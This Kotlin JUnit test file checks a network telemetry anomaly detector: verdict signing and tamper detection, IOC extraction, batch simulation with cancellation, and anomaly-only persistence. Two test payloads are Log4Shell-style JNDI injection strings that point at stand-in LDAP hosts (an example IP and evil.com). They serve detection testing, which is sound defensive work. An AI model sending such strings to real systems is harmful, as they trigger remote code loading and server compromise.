package com.saki.telemetry.engine

import com.saki.telemetry.core.EvidenceBoundsPolicy
import com.saki.telemetry.core.InMemoryHmacSigner
import com.saki.telemetry.core.IocExtractorEngine
import com.saki.telemetry.core.SakCryptoVault
import com.saki.telemetry.core.SessionAuthState
import com.saki.telemetry.model.GovernanceControl
import com.saki.telemetry.model.SimulationRunRecord
import com.saki.telemetry.model.TelemetryStore
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.cancel
import kotlinx.coroutines.flow.Flow
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.launch
import kotlinx.coroutines.runBlocking
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Pure-JVM verification of [CoreKernelOrchestrator] and [BatchSimulationRunner] via
 * [TelemetryStore] dependency inversion — runs without Room, WorkManager, or Robolectric.
 */
class CoreKernelOrchestratorTest {

    private class InMemoryTelemetryStore : TelemetryStore {
        val verdicts = MutableStateFlow<List<FlowAnomalyVerdict>>(emptyList())
        val runs = MutableStateFlow<List<SimulationRunRecord>>(emptyList())
        val controls = MutableStateFlow<List<GovernanceControl>>(emptyList())

        override val persistedVerdicts: Flow<List<FlowAnomalyVerdict>> = verdicts
        override val simulationRuns: Flow<List<SimulationRunRecord>> = runs
        override val governanceControls: Flow<List<GovernanceControl>> = controls

        override suspend fun persistVerdict(
            verdict: FlowAnomalyVerdict,
            nowEpochMs: Long,
            enforceRetentionNow: Boolean
        ) {
            verdicts.value = listOf(verdict) + verdicts.value
        }

        override suspend fun persistSimulationRun(run: SimulationRunRecord) {
            runs.value = listOf(run) + runs.value
        }

        override suspend fun enforceRetention(nowEpochMs: Long): Int = 0

        override suspend fun clearPersistedVerdicts() {
            verdicts.value = emptyList()
        }

        override suspend fun toggleGovernanceControl(controlId: String, verified: Boolean) {
            controls.value = controls.value.map {
                if (it.controlId == controlId) it.copy(isVerified = verified) else it
            }
        }

        override suspend fun ensureDefaultGovernanceControls() = Unit
    }

    @Test
    fun evaluateAndOrchestrate_boundsEnrichesAndSignsCompleteVerdict_SAK001() = runBlocking {
        val store = InMemoryTelemetryStore()
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector()
        val orchestrator = CoreKernelOrchestrator(
            detector = detector,
            cryptoVault = vault,
            iocExtractor = IocExtractorEngine(),
            boundsPolicy = EvidenceBoundsPolicy(),
            repository = store
        )

        val payload = FlowTelemetryPayload(
            flowId = "PURE-JVM-CRIT-1",
            sourceIp = "172.16.99.104",
            destinationIp = "10.0.1.25",
            destinationPort = 8443,
            payloadBytes = "POST /rpc \${jndi:ldap://198.51.100.42:1389/Exploit}".toByteArray(),
            timestampEpochMs = 1_760_000_000_000L
        )

        // Unsigned detector verdict must NOT verify until orchestrated & signed
        val unsigned = detector.evaluateFlowSync(payload)
        assertFalse(orchestrator.verifyVerdictSignature(unsigned))

        val verdict = orchestrator.evaluateAndOrchestrate(payload)

        assertEquals(ThreatTier.CRITICAL, verdict.threatTier)
        assertTrue(verdict.iocArtifacts.any { it.type == "DESER_GADGET" })
        assertTrue(orchestrator.verifyVerdictSignature(verdict))
        // SAK-001: stripping IOCs or editing explanation post-orchestration MUST fail verification
        assertFalse(orchestrator.verifyVerdictSignature(verdict.copy(iocArtifacts = emptyList())))
        assertFalse(orchestrator.verifyVerdictSignature(verdict.copy(explanation = "FORGED")))
        assertEquals(1, store.verdicts.value.size)
        assertEquals(1, orchestrator.liveAnomalyFeed.value.size)
        assertTrue(vault.state.value.authState != SessionAuthState.NOMINAL)
    }

    @Test
    fun batchSimulationRunner_runs1KBatchAndCancelsCooperativelyOnPureJvm() = runBlocking {
        val store = InMemoryTelemetryStore()
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector()
        val orchestrator = CoreKernelOrchestrator(
            detector = detector,
            cryptoVault = vault,
            iocExtractor = IocExtractorEngine(),
            boundsPolicy = EvidenceBoundsPolicy(),
            repository = store
        )
        val runner = BatchSimulationRunner(detector, orchestrator, vault, store)

        val result = runner.runBatch(AuditWorkloadSize.ONE_K)
        assertTrue(result.allAssertionsPassed)
        assertEquals(1_000, result.processedCount)
        assertEquals(1, store.runs.value.size)
        assertEquals(4, store.verdicts.value.size)
        assertTrue(store.verdicts.value.all { orchestrator.verifyVerdictSignature(it) })

        var cancelled = false
        val job = launch {
            try {
                runner.runBatch(AuditWorkloadSize.HUNDRED_K) { snapshot ->
                    if (snapshot.processedCount > 0) {
                        this@launch.cancel("Pure-JVM cancellation test")
                    }
                }
            } catch (_: CancellationException) {
                cancelled = true
            }
        }
        job.join()
        assertTrue("Expected cooperative CancellationException", cancelled)
        assertEquals(1, store.runs.value.size)
    }

    @Test
    fun evaluateAndOrchestrate_persistOnlyAnomalies_dropsBaselineFromStore() = runBlocking {
        val store = InMemoryTelemetryStore()
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector()
        val orchestrator = CoreKernelOrchestrator(
            detector = detector,
            cryptoVault = vault,
            iocExtractor = IocExtractorEngine(),
            boundsPolicy = EvidenceBoundsPolicy(),
            repository = store
        )

        val baselinePayload = FlowTelemetryPayload(
            flowId = "BASE-1",
            sourceIp = "10.0.0.1",
            destinationIp = "10.0.0.2",
            destinationPort = 443,
            payloadBytes = "HEALTHCHECK".toByteArray()
        )
        orchestrator.evaluateAndOrchestrate(baselinePayload, persistOnlyAnomalies = true)
        assertEquals("Baseline flow should not be persisted when persistOnlyAnomalies is true", 0, store.verdicts.value.size)

        val criticalPayload = FlowTelemetryPayload(
            flowId = "CRIT-1",
            sourceIp = "10.0.0.1",
            destinationIp = "10.0.0.2",
            destinationPort = 443,
            payloadBytes = "\${jndi:ldap://evil.com/a}".toByteArray()
        )
        orchestrator.evaluateAndOrchestrate(criticalPayload, persistOnlyAnomalies = true)
        assertEquals("Critical flow must be persisted when persistOnlyAnomalies is true", 1, store.verdicts.value.size)
    }
}
